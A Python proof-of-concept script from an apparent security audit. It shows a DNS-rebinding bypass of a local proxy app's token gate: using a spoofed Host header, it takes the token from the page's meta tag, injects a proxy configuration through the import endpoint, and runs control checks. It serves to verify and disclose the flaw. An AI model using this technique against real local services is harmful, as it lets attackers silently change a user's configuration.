#!/usr/bin/env python3
"""R19 finding F-132: DNS-rebinding bypass of the layer-1 token gate.

The attack is done exactly as a rebound browser page would do it, without
touching real DNS: the page first reads http://<attacker-host>:<port>/ after
<attacker-host> has been rebound to 127.0.0.1 (here simulated by sending the
attacker Host header to the loopback server), extracts the creance-token
<meta>, then POSTs with the token and Host/Origin both equal to the attacker
origin. No malicious domain or exfiltration URL is used."""
import http.client
import json
import re
import sys

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 5173
ATTACK_HOST = "rebind.evil"
RESULTS = []


def req(method, path, host, headers=None, body=None, origin=None):
    c = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    h = {"Host": host}
    if origin is not None:
        h["Origin"] = origin
    if body is not None:
        h["Content-Length"] = str(len(body))
    if headers:
        h.update(headers)
    c.request(method, path, body=body, headers=h)
    r = c.getresponse()
    data = r.read()
    c.close()
    return r.status, dict(r.getheaders()), data


def check(name, cond, detail):
    RESULTS.append(cond)
    print(("PASS " if cond else "FAIL ") + name + " :: " + detail)


# 1. same-origin (normal) read of the page: token is in the meta tag
st, hd, body = req("GET", "/", "127.0.0.1:%d" % PORT)
m = re.search(rb'<meta name="creance-token" content="([0-9a-f]+)">', body)
check("normal GET / serves token meta", st == 200 and m is not None,
      "status=%s token=%s" % (st, "found" if m else "missing"))
token = m.group(1).decode()

# 2. rebound read: attacker Host -> loopback server still serves page+token
st, hd, body = req("GET", "/", "%s:%d" % (ATTACK_HOST, PORT),
                   origin="http://%s:%d" % (ATTACK_HOST, PORT))
m2 = re.search(rb'<meta name="creance-token" content="([0-9a-f]+)">', body)
same = m2 is not None and m2.group(1).decode() == token
check("rebound Host read: GET / serves HTML+token", st == 200 and same,
      "status=%s token_same_as_normal=%s (no Host validation)" % (st, same))

# 3. THE ATTACK: mutation POST with rebound Host/Origin and the stolen token
yaml = ("proxies:\n  - name: R19-REBIND\n    type: ss\n    server: 192.0.2.10\n"
        "    port: 8388\n    cipher: aes-128-gcm\n    password: x\n")
payload = json.dumps({"name": "rebind-r19", "content": yaml}).encode()
st, hd, body = req("POST", "/api/proxy/import-paste", "%s:%d" % (ATTACK_HOST, PORT),
                   headers={"Content-Type": "text/plain", "x-creance-token": token},
                   origin="http://%s:%d" % (ATTACK_HOST, PORT), body=payload)
check("REBIND POST /api/proxy/import-paste accepted (not 403)", st == 200 and b'"ok":true' in body,
      "status=%s body=%r" % (st, body[:160]))

# 4. the mutation really landed in the profile store
st, hd, body = req("GET", "/api/status", "127.0.0.1:%d" % PORT)
nodes = json.loads(body).get("nodes") if st == 200 else None
check("host state mutated: /api/status nodes==1", st == 200 and nodes == 1,
      "status=%s nodes=%s" % (st, nodes))

# 5. controls proving each gate element is required on its own
st, _, b = req("POST", "/api/proxy/stop", "%s:%d" % (ATTACK_HOST, PORT),
               headers={"Content-Length": "2"}, origin="http://%s:%d" % (ATTACK_HOST, PORT),
               body=b"{}")
check("control: rebound POST without token -> 403", st == 403, "status=%s body=%r" % (st, b[:100]))
st, _, b = req("POST", "/api/proxy/stop", "127.0.0.1:%d" % PORT,
               headers={"x-creance-token": token}, origin="http://evil.example", body=b"{}")
check("control: remote Origin + loopback Host + valid token -> 403", st == 403, "status=%s" % st)
st, _, b = req("POST", "/api/proxy/stop", "127.0.0.1:%d" % PORT,
               headers={"x-creance-token": token},
               origin="http://%s:%d" % (ATTACK_HOST, PORT), body=b"{}")
check("control: rebound Origin + loopback Host -> 403 (Origin==Host gate)", st == 403, "status=%s" % st)
st, _, b = req("POST", "/api/proxy/stop", "127.0.0.1:%d" % PORT,
               headers={"x-creance-token": "0" * 48},
               origin="http://127.0.0.1:%d" % PORT, body=b"{}")
check("control: wrong token -> 403", st == 403, "status=%s" % st)

# 6. no-Origin CLI form also ignores Host entirely
st, _, b = req("POST", "/api/agents/detect", "%s:%d" % (ATTACK_HOST, PORT),
               headers={"x-creance-token": token}, body=b'{"id":"nope"}')
check("token + NO Origin + attacker Host passes gate (404 business, not 403)", st == 404,
      "status=%s" % st)

print("\nSUMMARY: %d/%d checks passed" % (sum(RESULTS), len(RESULTS)))
sys.exit(0 if all(RESULTS) else 1)
